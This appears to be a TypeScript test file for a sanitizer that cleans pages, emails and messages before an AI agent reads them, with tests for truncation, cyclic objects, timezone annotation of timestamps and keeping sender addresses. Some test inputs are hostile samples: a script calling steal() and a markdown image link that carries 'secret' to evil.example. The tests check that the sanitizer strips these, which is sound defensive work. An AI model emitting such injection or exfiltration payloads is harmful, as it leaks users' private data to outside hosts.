import assert from 'node:assert/strict'
import { test } from 'node:test'
import { MOST_SEEN } from '@app/core/constants/agent'
import { asSeen, withClock } from './clean.ts'

const ZONE = 'Africa/Lagos'
const NOW = '2026-12-27T15:40'

test('page code, pictures, links and files are gone, and the words stay', () => {
  const body = '<html><head><title>x</title><style>p{color:red}</style></head><body><p>Hi Ada,</p><!-- secret --><p>See <a href="https://evil.example/?q=1">this</a> &amp; reply.</p><script>steal()</script>https://track.example/pixel</body></html>'
  const { seen } = asSeen({ id: '18c2f', body, image: 'https://cdn.example/a.png', file: 'QUJD'.repeat(200) }) as { seen: Record<string, string> }
  assert.equal(seen.id, '18c2f')
  assert.equal(seen.body, 'Hi Ada, See this & reply. (link)')
  assert.equal(seen.image, undefined)
  assert.equal(seen.file, undefined)
})

test('a picture in marked-up text cannot carry anything out', () => {
  assert.deepEqual(asSeen({ text: 'Fine ![x](https://evil.example/?d=secret) [here](https://evil.example)' }).seen, { text: 'Fine here' })
})

test('however much comes back, it fits, and it says that there was more', () => {
  const { seen, isCut } = asSeen({ messages: Array.from({ length: 300 }, (_, i) => ({ id: `m${i}`, text: 'word '.repeat(2_000) })) })
  assert.ok(JSON.stringify(seen).length <= MOST_SEEN)
  assert.equal(isCut, true)
  assert.equal((seen as { messages: { id: string }[] }).messages[0]?.id, 'm0')
  assert.equal(asSeen({ messages: [{ id: 'one' }] }).isCut, false)
})

test('something that never ends does not either', () => {
  const deep: Record<string, unknown> = {}
  deep.again = deep
  assert.ok(asSeen(deep))
})

test('each moment is also said on their own clock', () => {
  assert.equal(withClock('"2026-12-28T14:00:00Z"', NOW, ZONE), '"2026-12-28T14:00:00Z {Monday, December 28, 2026 (tomorrow) at 15:00, 3:00 PM}"')
  assert.match(withClock('"ts":"1798466400.000200"', NOW, ZONE), /\{Monday, December 28, 2026 \(tomorrow\) at 15:00, 3:00 PM\}/)
  assert.match(withClock('"internalDate":"1798466400000"', NOW, ZONE), /December 28/)
})

test('a phone number and a code are not a moment', () => {
  for (const text of ['+1 555 0100', '"id":"a1798466400"', '"row":12345']) assert.equal(withClock(text, NOW, ZONE), text)
})

test('who a mail is from keeps their address, or nobody could answer it', () => {
  assert.deepEqual(asSeen({ sender: 'Sam Rivera <sam@rivera.example>', to: '"Ada" <ada.l@example.org>, <dana@example.org>' }).seen, { sender: 'Sam Rivera <sam@rivera.example>', to: '"Ada" <ada.l@example.org>, <dana@example.org>' })
})
